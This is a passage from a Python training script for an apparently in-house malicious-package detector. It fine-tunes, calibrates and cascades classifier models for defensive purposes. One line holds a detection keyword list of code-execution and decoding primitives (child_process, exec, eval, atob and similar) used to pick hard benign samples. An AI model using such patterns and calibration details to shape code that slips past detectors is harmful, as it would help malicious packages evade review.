        mix_ids.append(train_ids[idx_r]); mix_lbls.append(train_labels[idx_r])
        mix_tacs.append(train_tactics[idx_r]); mix_pts.append(train_pkg_types[idx_r])
        mix_tlog.append(anchor_logits_all[idx_r]); mix_w.append(hard_w); mix_kl.append(1.0)
    for idx_r in ben_all[:10000] + mal_all[:10000]:
        mix_ids.append(train_ids[idx_r]); mix_lbls.append(train_labels[idx_r])
        mix_tacs.append(train_tactics[idx_r]); mix_pts.append(train_pkg_types[idx_r])
        mix_tlog.append(anchor_logits_all[idx_r]); mix_w.append(1.0); mix_kl.append(1.0)

    prior_state = {k: v.detach().cpu().clone() for k, v in model.state_dict().items()}
    has_tok_proj = getattr(model, "tok_proj", None) is not None
    target_modules = get_student_lora_target_modules(has_tok_proj=has_tok_proj)
    modules_to_save = ["classifier", "tactic_head", "pkg_type_head", "tok_attn_gate", "win_emb_proj"]

    peft_model = None
    used_mode = ""
    for use_dora, use_rslora, alpha in (
        (try_dora, True, max(8, lora_r // 4)),
        (False, True, max(8, lora_r // 4)),
        (False, False, lora_r * 2),
    ):
        try:
            cfg = LoraConfig(
                r=lora_r, lora_alpha=alpha, lora_dropout=0.05, bias="none",
                target_modules=target_modules, modules_to_save=modules_to_save,
                use_dora=use_dora, use_rslora=use_rslora,
            )
            peft_model = get_peft_model(model, cfg)
            used_mode = f"dora={use_dora}, rslora={use_rslora}, r={lora_r}, alpha={alpha}"
            break
        except Exception as exc:
            print(f"  [{round_name}] LoraConfig fallback ({exc})", flush=True)
    assert peft_model is not None
    print(f"  [{round_name}] Adapter: {used_mode} | total_samples={len(mix_ids)} (aug={len(aug_items)})", flush=True)

    ds = AugReplayDataset(mix_ids, mix_lbls, mix_tacs, mix_pts, np.stack(mix_tlog), np.array(mix_w), np.array(mix_kl))
    loader = DataLoader(ds, batch_size=batch_size, shuffle=True, num_workers=8, pin_memory=True, collate_fn=_make_aug_collate(pad_id))
    optimizer = torch.optim.AdamW([p for p in peft_model.parameters() if p.requires_grad], lr=lr, weight_decay=0.01)
    total_steps = max(1, len(loader) * epochs)
    scheduler = get_cosine_schedule_with_warmup(optimizer, int(total_steps * 0.1), total_steps)

    for ep in range(1, epochs + 1):
        ep_t0 = time.time()
        peft_model.train()
        rloss = 0.0
        for step_i, batch in enumerate(loader):
            optimizer.zero_grad(set_to_none=True)
            input_ids = batch["input_ids"].to(device, non_blocking=True)
            attention_mask = batch["attention_mask"].to(device, non_blocking=True)
            labels = batch["labels"].to(device, non_blocking=True)
            tactics = batch["tactics"].to(device, non_blocking=True)
            ptypes = batch["pkg_types"].to(device, non_blocking=True)
            weights = batch["weights"].to(device, non_blocking=True)
            t_logits = batch["teacher_logits"].to(device, non_blocking=True)
            kl_masks = batch["kl_masks"].to(device, non_blocking=True)
            with torch.amp.autocast("cuda", dtype=torch.bfloat16):
                logits, tac_logits, pt_logits, _ = peft_model.base_model.model.forward_with_aux(input_ids, attention_mask)
                loss_hard = asymmetric_focal_ce_loss(logits, labels, weights=weights, fp_weight=fp_weight, fn_weight=fn_weight, gamma=1.25)
                T = 2.0
                kl_per_row = F.kl_div(F.log_softmax(logits / T, dim=-1), F.softmax(t_logits / T, dim=-1), reduction="none").sum(dim=-1) * (T * T)
                loss_kl = (kl_per_row * kl_masks).sum() / kl_masks.sum().clamp_min(1.0)
                loss_aux = F.cross_entropy(tac_logits, tactics) + F.cross_entropy(pt_logits, ptypes)
                loss = 0.62 * loss_hard + 0.30 * loss_kl + 0.08 * loss_aux
            loss.backward()
            torch.nn.utils.clip_grad_norm_(peft_model.parameters(), 1.0)
            optimizer.step()
            scheduler.step()
            rloss += float(loss.item())
            if (step_i + 1) % 50 == 0 or (step_i + 1) == len(loader):
                print(f"  [{round_name} Ep {ep}/{epochs} Step {step_i + 1}/{len(loader)}] loss={rloss / (step_i + 1):.4f} ({time.time() - ep_t0:.1f}s)", flush=True)
        _log_gpu(f"{round_name}-Ep{ep}")

    after_clean, _ = evaluate_packages_pytorch(
        peft_model, dev_val_clean, dev_clean_ids, dev_clean_spans, pad_id, device,
        is_hf_model=False, target_specificity=target_specificity, tag=f"{round_name}-AfterClean",
    )
    after_aug = _eval_dev_aug(peft_model, dev_val_aug, fast_tok, pad_id, device)
    print(f"  [{round_name}-AfterAug]  {after_aug}", flush=True)

    b_auc = before_clean["calibrated"]["roc_auc"]
    a_auc = after_clean["calibrated"]["roc_auc"]
    accepted = (
        (a_auc >= b_auc - 0.002)
        and (after_aug["mal_aug_rec"] >= min_mal_aug_rec)
        and (after_aug["hook_rec"] >= min_hook_rec)
        and (after_aug["t2_fpr"] <= max_t2_fpr)
        and (after_aug["composite"] > before_aug["composite"] + 0.01)
    )

    save_adapter_dir.mkdir(parents=True, exist_ok=True)
    peft_model.save_pretrained(str(save_adapter_dir), save_embedding_layers=False)
    if accepted:
        print(f"  [{round_name}] ACCEPTED (clean_AUC {b_auc:.5f}->{a_auc:.5f} | aug_comp {before_aug['composite']:.4f}->{after_aug['composite']:.4f}) -> merging.", flush=True)
        merged = peft_model.merge_and_unload()
        _assert_no_peft_wrappers(merged)
        return merged, {"clean": after_clean, "aug": after_aug, "before_aug": before_aug}, True

    print(f"  [{round_name}] REJECTED (clean_AUC {b_auc:.5f}->{a_auc:.5f} | aug_comp {before_aug['composite']:.4f}->{after_aug['composite']:.4f}) -> reverting.", flush=True)
    unloaded = peft_model.unload()
    unloaded.load_state_dict(prior_state)
    _assert_no_peft_wrappers(unloaded)
    return unloaded, {"clean": before_clean, "aug": before_aug}, False


def _fit_l2_logistic(X: np.ndarray, y: np.ndarray, l2: float = 0.05, steps: int = 500) -> Tuple[np.ndarray, float]:
    X_t = torch.tensor(X, dtype=torch.float32)
    y_t = torch.tensor(y, dtype=torch.float32)
    n_neg = max(1.0, float((y == 0).sum()))
    n_pos = max(1.0, float((y == 1).sum()))
    pw = torch.where(y_t == 0, torch.full_like(y_t, 0.5 / n_neg), torch.full_like(y_t, 0.5 / n_pos)) * float(len(y))
    w = torch.zeros(X.shape[1], dtype=torch.float32, requires_grad=True)
    b = torch.zeros(1, dtype=torch.float32, requires_grad=True)
    opt = torch.optim.Adam([w, b], lr=0.05)
    for _ in range(steps):
        opt.zero_grad()
        logits = X_t @ w + b
        loss = (F.binary_cross_entropy_with_logits(logits, y_t, reduction="none") * pw).mean() + l2 * (w ** 2).sum()
        loss.backward()
        opt.step()
    return w.detach().numpy().astype(np.float64), float(b.detach().item())


def build_v73_banks_and_calibrate(
    out_model_dir: Path,
    mil_bags: List[Dict[str, Any]],
    aug_items: List[Dict[str, Any]],
    dev_val_clean: List[Dict[str, Any]],
    dev_val_aug: List[Dict[str, Any]],
    beast_ckpt_path: Path,
    titan_ckpt_path: Path,
    device: torch.device,
    target_specificity: float = 0.992,
) -> Dict[str, Any]:
    from stage2_filter import PackGuardStage2Model, _is_obf_or_decoded_eval_window

    helper_cfg = {"threshold": 0.50, "mil_aggregator": None, "cascade": {"enabled": False}}
    (out_model_dir / "best_threshold.json").write_text(json.dumps(helper_cfg), encoding="utf-8")

    fast_threads = min(24, os.cpu_count() or 12)
    ort_m = PackGuardStage2Model(model_dir=out_model_dir, threads=fast_threads, enable_cache=False)
    pad_id = ort_m.pad_id

    print("\n=== STAGE E: Hard-Negative 32k Prototype Bank + OOF MIL + Tight 3-Tier Calibration ===", flush=True)

    # 1. Hard-negative & clean prototype bank
    rng_pb = random.Random(42)
    mal_bags = [b for b in mil_bags if int(b["label"]) == 1 and b.get("source") != "trojan_needle_bag"]
    ben_bags = [b for b in mil_bags if int(b["label"]) == 0]
    rng_pb.shuffle(mal_bags); rng_pb.shuffle(ben_bags)

    hard_ben_wins: List[str] = []
    for b in ben_bags:
        for w in b.get("windows") or []:
            if not isinstance(w, str):
                continue
            if w.startswith("// [INSTALL_SCRIPTS]") or any(k in w for k in ("child_process", "exec(", "execSync(", "spawn(", "eval(", "new Function", "atob(", "Buffer.from(")):
                hard_ben_wins.append(w)
                if len(hard_ben_wins) >= 4000:
                    break
        if len(hard_ben_wins) >= 4000:
            break

    pb_ids: List[List[int]] = []
    pb_spans: List[Tuple[int, int, int]] = []
    for b in mal_bags[:16000] + ben_bags[:12000]:
        ws = list(b.get("windows") or [])[:6]
        s = len(pb_ids)
        pb_ids.extend([e.ids[:512] for e in ort_m.tokenizer.encode_batch(ws)] if ws else [])
        pb_spans.append((s, len(pb_ids), int(b["label"])))
    if hard_ben_wins:
        s = len(pb_ids)
        pb_ids.extend([e.ids[:512] for e in ort_m.tokenizer.encode_batch(hard_ben_wins)])
        pb_spans.append((s, len(pb_ids), 0))
    aug_ben_ids = [it["ids"][:512] for it in aug_items if int(it["label"]) == 0]
    if aug_ben_ids:
        s = len(pb_ids)
        pb_ids.extend(aug_ben_ids)
        pb_spans.append((s, len(pb_ids), 0))

    def _collect_bank(ckpt_path: Path, bs: int) -> Tuple[np.ndarray, np.ndarray]:
        ckpt = torch.load(str(ckpt_path), map_location="cpu")
        mdl = PackGuardFusedRoPEModel(**ckpt["config"]).to(device)
        mdl.load_state_dict(ckpt["model_state_dict"], strict=False)
        mdl.eval()
        bins_l, embs_l = [], []
        with torch.no_grad():
            for i in range(0, len(pb_ids), bs):
                chunk = pb_ids[i : i + bs]
                ml = max(2, max(len(x) for x in chunk))
                in_ids = torch.full((len(chunk), ml), pad_id, dtype=torch.long)
                att = torch.zeros((len(chunk), ml), dtype=torch.long)
                for j, x in enumerate(chunk):
                    in_ids[j, : len(x)] = torch.tensor(x, dtype=torch.long)
                    att[j, : len(x)] = 1
                with torch.amp.autocast("cuda", dtype=torch.bfloat16):
                    b_l, _, _, w_e = mdl.forward_with_aux(in_ids.to(device), att.to(device))
                bins_l.append(b_l.float().cpu().numpy())
                embs_l.append(w_e.float().cpu().numpy())
        del mdl, ckpt
        gc.collect(); torch.cuda.empty_cache()
        all_b = np.concatenate(bins_l, axis=0)
        all_e = np.concatenate(embs_l, axis=0)
        ben_e, mal_e = [], []
        for s, e, lbl in pb_spans:
            if e <= s:
                continue
            if lbl == 0:
                ben_e.append(all_e[s:e])
            else:
                mrgs = all_b[s:e, 1] - all_b[s:e, 0]
                ti = s + int(np.argmax(mrgs))
                if mrgs[ti - s] > 0.5:
                    mal_e.append(all_e[ti : ti + 1])
        p_b = _select_diverse_prototypes(np.concatenate(ben_e, axis=0), k=32768) if ben_e else np.zeros((0, 64), dtype=np.float32)
        p_m = _select_diverse_prototypes(np.concatenate(mal_e, axis=0), k=32768) if mal_e else np.zeros((0, 64), dtype=np.float32)
        return p_m.astype(np.float16), p_b.astype(np.float16)

    p_mal_f16, p_ben_f16 = _collect_bank(beast_ckpt_path, bs=192)
    t_mal_f16, t_ben_f16 = _collect_bank(titan_ckpt_path, bs=64)
    np.savez_compressed(str(out_model_dir / "prototype_bank.npz"), P_mal=p_mal_f16, P_ben=p_ben_f16, T_mal=t_mal_f16, T_ben=t_ben_f16)
    proto_bank = {"P_mal": p_mal_f16.astype(np.float32), "P_ben": p_ben_f16.astype(np.float32), "T_mal": t_mal_f16.astype(np.float32), "T_ben": t_ben_f16.astype(np.float32)}
    print(f"  Saved `prototype_bank.npz`: P_mal={p_mal_f16.shape}, P_ben={p_ben_f16.shape}, T_mal={t_mal_f16.shape}, T_ben={t_ben_f16.shape}", flush=True)

    # 2. Score combined dev_val_clean + dev_val_aug with max_windows=48, max_k_beast=8
    cal_pkgs = dev_val_clean + dev_val_aug
    n_clean = len(dev_val_clean)
    cal_w = np.array([1.0] * n_clean + [0.7] * len(dev_val_aug), dtype=np.float32)
    max_w = 8
    max_w_judge = 2

    raw_wins: List[str] = []
    raw_spans: List[Tuple[int, int]] = []
    for p in cal_pkgs:
        ws = list(p["windows"])[:48]
        s = len(raw_wins)
        raw_wins.extend(ws)
        raw_spans.append((s, len(raw_wins)))
    raw_ids = [e.ids[:512] for e in ort_m.tokenizer.encode_batch(raw_wins)]

    d_s_bin, _, _, _ = ort_m._run_onnx_tokens_batch(
        ort_m.scout_session, "scout", ort_m.scout_inputs, ort_m.scout_outputs,
        raw_ids, batch_size=64, include_tactics=False, include_emb=False, include_pkg_type=False,
    )

    t2_ids: List[List[int]] = []
    t2_metas: List[List[Dict[str, Any]]] = []
    t2_wins: List[List[str]] = []
    t2_spans: List[Tuple[int, int]] = []
    for p, (rs, re_) in zip(cal_pkgs, raw_spans):
        ws = list(p["windows"])[:48]
        wms = list(p.get("win_meta") or [{} for _ in ws])[:48]
        chosen = list(range(len(ws))) if len(ws) <= max_w else ort_m._select_tier2_indices(d_s_bin[rs:re_], ws, wms, max_k=max_w)
        ts = len(t2_ids)
        for ci in chosen:
            t2_ids.append(raw_ids[rs + ci])
        t2_metas.append([wms[ci] if ci < len(wms) else {} for ci in chosen])
        t2_wins.append([ws[ci] for ci in chosen])
        t2_spans.append((ts, len(t2_ids)))

    d_b_bin, d_b_tac, d_b_emb, d_b_pt = ort_m._run_onnx_tokens_batch(
        ort_m.beast_session, "beast", ort_m.beast_inputs, ort_m.beast_outputs,
        t2_ids, batch_size=64, include_tactics=True, include_emb=True, include_pkg_type=True,
    )

    # 3. 5-Fold OOF NeedleAttentionMIL (aug weight 0.5, final bias/temp strictly on dev_val_clean @ 0.994)
    cal_w = np.array([1.0] * n_clean + [0.5] * len(dev_val_aug), dtype=np.float32)
    y_cal = np.array([int(p["label"]) for p in cal_pkgs], dtype=np.int64)
    w_feats_list, w_masks_list, stats_list = [], [], []
    for sub_m, (s, e) in zip(t2_metas, t2_spans):
        if e <= s:
            pad_wf = np.zeros((max_w, MIL_WIN_BASE_DIM), dtype=np.float32)
            msk = np.zeros((max_w,), dtype=bool); msk[0] = True
            nst = np.zeros((NEEDLE_STAT_DIM,), dtype=np.float32)
        else:
            wf, nst = build_bag_inputs_numpy(
                d_b_bin[s:e], sub_m,
                tac_logits=(d_b_tac[s:e] if d_b_tac is not None else None),
                win_emb=(d_b_emb[s:e] if d_b_emb is not None else None),
                proto_bank=proto_bank,
                pkg_type_logits=(d_b_pt[s:e] if d_b_pt is not None else None),
            )
            cur_w = min(max_w, len(wf))
            pad_wf = np.zeros((max_w, MIL_WIN_BASE_DIM), dtype=np.float32)
            pad_wf[:cur_w] = wf[:cur_w]
            msk = np.zeros((max_w,), dtype=bool); msk[:cur_w] = True
        w_feats_list.append(pad_wf); w_masks_list.append(msk); stats_list.append(nst)

    W_val = np.stack(w_feats_list).astype(np.float32)
    M_val = np.stack(w_masks_list)
    S_val = np.stack(stats_list).astype(np.float32)
    valid_rows = W_val[M_val]
    win_mean = valid_rows.mean(axis=0)
    win_scale = np.maximum(valid_rows.std(axis=0), 1e-4)
    win_scale[:64] = 1e6; win_scale[74:86] = 1e6
    stat_mean = S_val.mean(axis=0)
    stat_scale = np.maximum(S_val.std(axis=0), 1e-4)

    Wn_t = torch.tensor((W_val - win_mean) / win_scale, dtype=torch.float32, device=device)
    Mt_t = torch.tensor(M_val, dtype=torch.bool, device=device)
    Sn_t = torch.tensor((S_val - stat_mean) / stat_scale, dtype=torch.float32, device=device)
    RawTop1_t = torch.tensor(S_val[:, 0], dtype=torch.float32, device=device)
    Yt_t = torch.tensor(y_cal.astype(np.float32), dtype=torch.float32, device=device)
    Cw_t = torch.tensor(cal_w, dtype=torch.float32, device=device)
    n_neg_f, n_pos_f = max(1.0, float((y_cal == 0).sum())), max(1.0, float((y_cal == 1).sum()))
    pw = torch.where(Yt_t == 0, torch.full_like(Yt_t, 0.5 / n_neg_f), torch.full_like(Yt_t, 0.5 / n_pos_f)) * float(len(y_cal)) * Cw_t
    m_center = float(0.5 * (np.median(S_val[y_cal == 0, 0]) + np.median(S_val[y_cal == 1, 0])))

    rng_np = np.random.RandomState(42)
    perm = rng_np.permutation(len(y_cal))
    oof_logits = np.zeros((len(y_cal),), dtype=np.float64)
    for val_idx in np.array_split(perm, 5):
        tr_idx = np.setdiff1d(perm, val_idx)
        m_f = NeedleAttentionMIL(residual_scale=0.55).to(device)
        o_f = torch.optim.AdamW(m_f.parameters(), lr=2e-3, weight_decay=0.35)
        torch.manual_seed(42)
        for _ in range(180):
            o_f.zero_grad()
            out_l = m_f(Wn_t[tr_idx], Mt_t[tr_idx], Sn_t[tr_idx] + 0.08 * torch.randn_like(Sn_t[tr_idx]), raw_top1=RawTop1_t[tr_idx])
            loss = (F.binary_cross_entropy_with_logits(out_l - m_center, Yt_t[tr_idx], reduction="none") * pw[tr_idx]).mean()
            loss.backward(); o_f.step()
        with torch.no_grad():
            oof_logits[val_idx] = m_f(Wn_t[val_idx], Mt_t[val_idx], Sn_t[val_idx], raw_top1=RawTop1_t[val_idx]).float().cpu().numpy()

    raw_clean_auc = compute_roc_auc(y_cal[:n_clean], S_val[:n_clean, 0])
    oof_clean_auc = compute_roc_auc(y_cal[:n_clean], oof_logits[:n_clean])
    mil_model = NeedleAttentionMIL(residual_scale=0.55).to(device)
    opt = torch.optim.AdamW(mil_model.parameters(), lr=2e-3, weight_decay=0.35)
    torch.manual_seed(42)
    for _ in range(180):
        opt.zero_grad()
        out_l = mil_model(Wn_t, Mt_t, Sn_t + 0.08 * torch.randn_like(Sn_t), raw_top1=RawTop1_t)
        loss = (F.binary_cross_entropy_with_logits(out_l - m_center, Yt_t, reduction="none") * pw).mean()
        loss.backward(); opt.step()

    print(f"  [NeedleMIL 5-Fold OOF] clean_OOF_AUC={oof_clean_auc:.5f} (raw={raw_clean_auc:.5f})", flush=True)
    if oof_clean_auc < raw_clean_auc - 0.001:
        print("  [NeedleMIL Gate] Clamping nonlinear branch to monotonic top1_skip.", flush=True)
        with torch.no_grad():
            mil_model.fc2.weight.zero_(); mil_model.fc2.bias.zero_()

    with torch.no_grad():
        final_cal_logits = mil_model(Wn_t, Mt_t, Sn_t, raw_top1=RawTop1_t).float().cpu().numpy().astype(np.float64)
    n_neg_clean = max(1, int((y_cal[:n_clean] == 0).sum()))
    cal_target = min(0.994, (n_neg_clean - 1) / n_neg_clean)
    bias, temp = _fit_centered_logit_calibration(final_cal_logits[:n_clean], y_cal[:n_clean], target_specificity=cal_target)
    final_mil = mil_model.export_numpy_dict(win_mean, win_scale, stat_mean, stat_scale, enabled=True, logit_bias=bias, logit_temperature=temp)
    z_beast_pkg = (final_cal_logits - bias) / max(temp, 1e-3)
    p_beast_pkg = 1.0 / (1.0 + np.exp(-np.clip(z_beast_pkg, -30.0, 30.0)))

    # 4. Tier-3 Titan-Judge calibration + symmetric band keeping max(ben_esc, mal_esc) <= 0.14
    wide_mask = (p_beast_pkg >= 0.08) & (p_beast_pkg <= 0.92)
    clear_ben_idx = np.where((y_cal == 0) & (~wide_mask))[0]
    clear_mal_idx = np.where((y_cal == 1) & (~wide_mask))[0]
    rng_np.shuffle(clear_ben_idx); rng_np.shuffle(clear_mal_idx)
    eval_t3_mask = wide_mask.copy()
    eval_t3_mask[clear_ben_idx[:150]] = True
    eval_t3_mask[clear_mal_idx[:150]] = True

    t3_toks: List[List[int]] = []
    t3_spans: Dict[int, Tuple[int, int]] = {}
    for pi, ((s, e), sub_m, sub_w) in enumerate(zip(t2_spans, t2_metas, t2_wins)):
        if e <= s or not eval_t3_mask[pi]:
            continue
        sel_j = ort_m._select_tier3_indices(d_b_bin[s:e], sub_w, sub_m, max_k=max_w_judge)
        js = len(t3_toks)
        for ji in sel_j:
            t3_toks.append(t2_ids[s + ji])
        t3_spans[pi] = (js, len(t3_toks))

    judge_low, judge_high = 0.36, 0.64
    for delta in np.arange(0.02, 0.22, 0.02):
        lo = round(0.50 - float(delta), 2)
        hi = round(0.50 + float(delta), 2)
        p_c = p_beast_pkg[:n_clean]
        y_c = y_cal[:n_clean]
        b_esc = float(np.mean((p_c[y_c == 0] >= lo) & (p_c[y_c == 0] <= hi)))
        m_esc = float(np.mean((p_c[y_c == 1] >= lo) & (p_c[y_c == 1] <= hi)))
        if max(b_esc, m_esc) <= 0.11:
            judge_low, judge_high = lo, hi
        else:
            break
    print(f"  [Tier-3 Band Selection] judge_low={judge_low:.2f}, judge_high={judge_high:.2f} (max_k_judge={max_w_judge})", flush=True)

    tier3_cfg: Dict[str, Any] = {"enabled": False}
    final_out_logits = z_beast_pkg.copy()
    band_mask = (p_beast_pkg >= judge_low) & (p_beast_pkg <= judge_high)
    if ort_m.titan_session is not None and t3_toks:
        print(f"  [Titan Stage-E] Scoring {len(t3_spans)} pkgs ({len(t3_toks)} windows)...", flush=True)
        d_t_bin, _, d_t_emb, _ = ort_m._run_onnx_tokens_batch(
            ort_m.titan_session, "titan", ort_m.titan_inputs, ort_m.titan_outputs,
            t3_toks, batch_size=32, include_tactics=False, include_emb=True, include_pkg_type=False,
        )
        t_top1 = np.zeros((len(cal_pkgs),), dtype=np.float64)
        t_top2 = np.zeros((len(cal_pkgs),), dtype=np.float64)
        t_pdiff = np.zeros((len(cal_pkgs),), dtype=np.float64)
        t_proto_only = {"P_mal": proto_bank["T_mal"], "P_ben": proto_bank["T_ben"]}
        for pi, (js, je) in t3_spans.items():
            if je <= js:
                continue
            tm = np.sort((d_t_bin[js:je, 1] - d_t_bin[js:je, 0]).astype(np.float64))[::-1]
            t_top1[pi] = float(tm[0])
            t_top2[pi] = float(tm[1]) if len(tm) >= 2 else float(tm[0])
            if d_t_emb is not None and len(proto_bank["T_mal"]) > 0 and len(proto_bank["T_ben"]) > 0:
                pf = compute_prototype_similarity_features(d_t_emb[js:je], t_proto_only)
                t_pdiff[pi] = float(np.max(pf[:, 4]))

        X_fuse = np.stack([z_beast_pkg, t_top1, t_top2, t_pdiff], axis=1)
        sub_idx = np.where(eval_t3_mask)[0]
        w_all, b_all = _fit_l2_logistic(X_fuse[sub_idx], y_cal[sub_idx], l2=0.05, steps=500)
        w_all[0] = max(0.45, float(w_all[0]))
        w_all[1] = max(0.15, float(w_all[1]))
        # Fit cal_bias / cal_temp STRICTLY on clean dev_val_clean rows at 0.995 specificity
        sub_clean_idx = sub_idx[sub_idx < n_clean]
        z_t3_clean = X_fuse[sub_clean_idx] @ w_all + b_all
        t3_target = min(0.995, (n_neg_clean - 1) / n_neg_clean)
        b_t3, t_t3 = _fit_centered_logit_calibration(z_t3_clean, y_cal[sub_clean_idx], target_specificity=t3_target)
        z_t3_cal_full = (X_fuse @ w_all + b_all - b_t3) / max(t_t3, 1e-3)
        final_out_logits = np.where(band_mask, z_t3_cal_full, z_beast_pkg)

        tier3_cfg = {
            "enabled": True,
            "judge_low": judge_low,
            "judge_high": judge_high,
            "max_k_judge": max_w_judge,
            "judge_decisive_low": 0.18,
            "judge_decisive_high": 0.82,
            "timeout_ms": 1500.0,
            "titan_cpu_mem_arena": True,
            "w_beast": round(float(w_all[0]), 6),
            "w_titan_top1": round(float(w_all[1]), 6),
            "w_titan_top2": round(float(w_all[2]), 6),
            "w_titan_proto_diff": round(float(w_all[3]), 6),
            "fuse_bias": round(float(b_all), 6),
            "cal_bias": round(float(b_t3), 6),
            "cal_temp": round(float(t_t3), 6),
        }

    y_final_prob = 1.0 / (1.0 + np.exp(-np.clip(final_out_logits, -30.0, 30.0)))
    m_clean_05 = evaluate_metrics_at_threshold(y_cal[:n_clean], y_final_prob[:n_clean], 0.50)
    print(f"  [Live 3-Tier dev_val_clean @0.50] AUC={m_clean_05['roc_auc']:.5f} | Recall={m_clean_05['recall']*100:.2f}% | FP={m_clean_05['fp']}", flush=True)

    # 5. Recall-safe Scout benign exit & Beast top-2 fast benign exit
    scout_margins_flat = (d_s_bin[:, 1] - d_s_bin[:, 0]).astype(np.float64)
    scout_margin_pkg = np.array([float(np.max(scout_margins_flat[s:e])) if e > s else -30.0 for s, e in raw_spans], dtype=np.float64)
    is_obf_pkg = np.array(
        [any(_is_obf_or_decoded_eval_window(w, m) for w, m in zip(list(p["windows"])[:48], list(p.get("win_meta") or [{}] * len(p["windows"]))[:48])) for p in cal_pkgs],
        dtype=bool,
    )
    is_inst_pkg = np.array([any(m.get("is_install") for m in (p.get("win_meta") or [])[:48]) for p in cal_pkgs], dtype=bool)
    mal_catchable = np.sort(scout_margin_pkg[(y_cal == 1) & (y_final_prob >= 0.30) & (~is_obf_pkg) & (~is_inst_pkg)])
    if len(mal_catchable) == 0:
        mal_catchable = np.sort(scout_margin_pkg[y_cal == 1])

    q_val = float(np.quantile(mal_catchable, 0.0002)) if len(mal_catchable) else -4.0
    scout_low_margin = float(min(-3.2, max(-5.8, q_val - 0.30)))
    tau_low = float(1.0 / (1.0 + np.exp(-scout_low_margin)))
    ben_clean_m = scout_margin_pkg[(y_cal == 0) & (~is_obf_pkg) & (~is_inst_pkg)]
    ben_exit_frac = float(np.mean(ben_clean_m < scout_low_margin)) if len(ben_clean_m) else 0.0

    a_slope, c_inter = np.polyfit(scout_margin_pkg, final_out_logits, 1)
    a_slope = float(max(0.25, min(2.0, a_slope)))
    scout_temp = 1.0 / a_slope
    scout_bias = -float(c_inter) / a_slope
    if (scout_low_margin - scout_bias) / max(scout_temp, 1e-3) > -3.5:
        scout_bias = float(scout_low_margin + 3.5 * scout_temp)

    ben_plain_m = scout_margin_pkg[(y_cal == 0) & (~is_obf_pkg)]
    max_ben_m = float(np.max(ben_plain_m)) if len(ben_plain_m) else -30.0
    scout_high_margin = float(max(6.8, max_ben_m + 1.5))
    tau_high = float(min(0.99995, 1.0 / (1.0 + np.exp(-scout_high_margin)))) if scout_high_margin < 10.0 else 0.99995
    mal_plain_m = scout_margin_pkg[(y_cal == 1) & (~is_obf_pkg)]
    mal_exit_frac = float(np.mean(mal_plain_m >= scout_high_margin)) if len(mal_plain_m) else 0.0

    # Beast top-2 fast benign exit margin
    beast_top2_m = np.array(
        [float(np.max(d_b_bin[s : min(e, s + 2), 1] - d_b_bin[s : min(e, s + 2), 0])) if e > s else -30.0 for s, e in t2_spans],
        dtype=np.float64,
    )
    mal_t2_catch = beast_top2_m[(y_cal == 1) & (y_final_prob >= 0.30) & (~is_obf_pkg) & (~is_inst_pkg) & np.array([(e - s) > 2 for s, e in t2_spans])]
    q2_val = float(np.quantile(mal_t2_catch, 0.0002)) if len(mal_t2_catch) else -4.0
    beast_fast_ben_margin = float(min(-3.0, max(-5.8, q2_val - 0.30)))

    print(
        f"  [Cascade Calibration] scout_low_m={scout_low_margin:.3f} (ben_exit={ben_exit_frac*100:.1f}%) | "
        f"scout_high_m={scout_high_margin:.3f} (mal_exit={mal_exit_frac*100:.1f}%) | beast_fast_ben_m={beast_fast_ben_margin:.3f}",
        flush=True,
    )

    payload = {
        "version": "v7.3",
        "threshold": 0.50,
        "target_specificity": cal_target,
        "cascade": {
            "enabled": True,
            "max_windows": 48,
            "max_k_beast": 8,
            "tau_scout_low": round(tau_low, 5),
            "tau_scout_high": round(tau_high, 5),
            "scout_low_margin": round(scout_low_margin, 4),
            "scout_high_margin": round(scout_high_margin, 4),
            "scout_max_spread": 2.5,
            "scout_bias": round(float(scout_bias), 4),
            "scout_temperature": round(float(scout_temp), 4),
            "beast_fast_ben_enabled": True,
            "beast_fast_ben_margin": round(beast_fast_ben_margin, 4),
            "beast_top1_mal_prob": 0.88,
            "dev_val_benign_exit_rate": round(ben_exit_frac, 4),
            "dev_val_malware_exit_rate": round(mal_exit_frac, 4),
            "tier3": tier3_cfg,
        },
        "mil_aggregator": final_mil,
        "dev_val_clean_3tier_at_0_50": m_clean_05,
        "dev_val_clean_3tier_at_0_62": evaluate_metrics_at_threshold(y_cal[:n_clean], y_final_prob[:n_clean], 0.62),
    }
    (out_model_dir / "best_threshold.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return payload


def main() -> None:
    parser = argparse.ArgumentParser(description="PackGuard Stage 2 v7.3 Transform-Invariant DoRA/rsLoRA Pipeline")
    parser.add_argument("--v71-dir", default="/home/USER/v7_1_sandbox")
    parser.add_argument("--v72-dir", default="/home/USER/v7_2_sandbox")
    parser.add_argument("--common-py", default=None)
    parser.add_argument("--out-dir", default="/home/USER/v7_3_sandbox/output")
    parser.add_argument("--target-specificity", type=float, default=0.992)
    parser.add_argument("--seed", type=int, default=42)
    args = parser.parse_args()

    random.seed(args.seed); np.random.seed(args.seed); torch.manual_seed(args.seed)
    torch.backends.cuda.matmul.allow_tf32 = True
    torch.backends.cudnn.allow_tf32 = True
    if not torch.cuda.is_available():
        raise RuntimeError("CUDA GPU required for Stage 2 v7.3.")
    device = torch.device("cuda")
    print(f"[PackGuard v7.3] GPU: {torch.cuda.get_device_name(0)} ({torch.cuda.get_device_properties(0).total_memory / 1e9:.1f} GB)", flush=True)

    v71_dir = Path(args.v71_dir).resolve()
    v72_dir = Path(args.v72_dir).resolve()
    ds_dir = v71_dir / "dataset"
    v71_ckpt = v71_dir / "output" / "checkpoints"
    v72_ckpt = v72_dir / "output" / "checkpoints"
    out_dir = Path(args.out_dir).resolve()
    ckpt_dir = out_dir / "checkpoints"
    model_int8_dir = out_dir / "model_int8"
    ckpt_dir.mkdir(parents=True, exist_ok=True)
    model_int8_dir.mkdir(parents=True, exist_ok=True)

    for req in (
        v71_ckpt / "teacher_cache_v7_1.pt",
        ds_dir / "train_packages_mil.jsonl",
        ds_dir / "dev_val_packages.jsonl",
        ds_dir / "fresh_unseen_audit.jsonl",
        v72_ckpt / "beast_v7_2.pt",
        v72_ckpt / "scout_v7_2.pt",
        v72_ckpt / "titan_v7_2.pt",
    ):
        if not req.is_file():
            raise FileNotFoundError(f"Missing required cache/checkpoint/dataset: {req}")

    common_mod = _load_common_py(Path(args.common_py).resolve() if args.common_py else None)
    hf_tok = AutoTokenizer.from_pretrained("answerdotai/ModernBERT-base")
    hf_tok.save_pretrained(str(model_int8_dir))
    pad_id = hf_tok.pad_token_id if hf_tok.pad_token_id is not None else 50283
    fast_tok = Tokenizer.from_file(str(model_int8_dir / "tokenizer.json"))
    fast_tok.no_truncation()
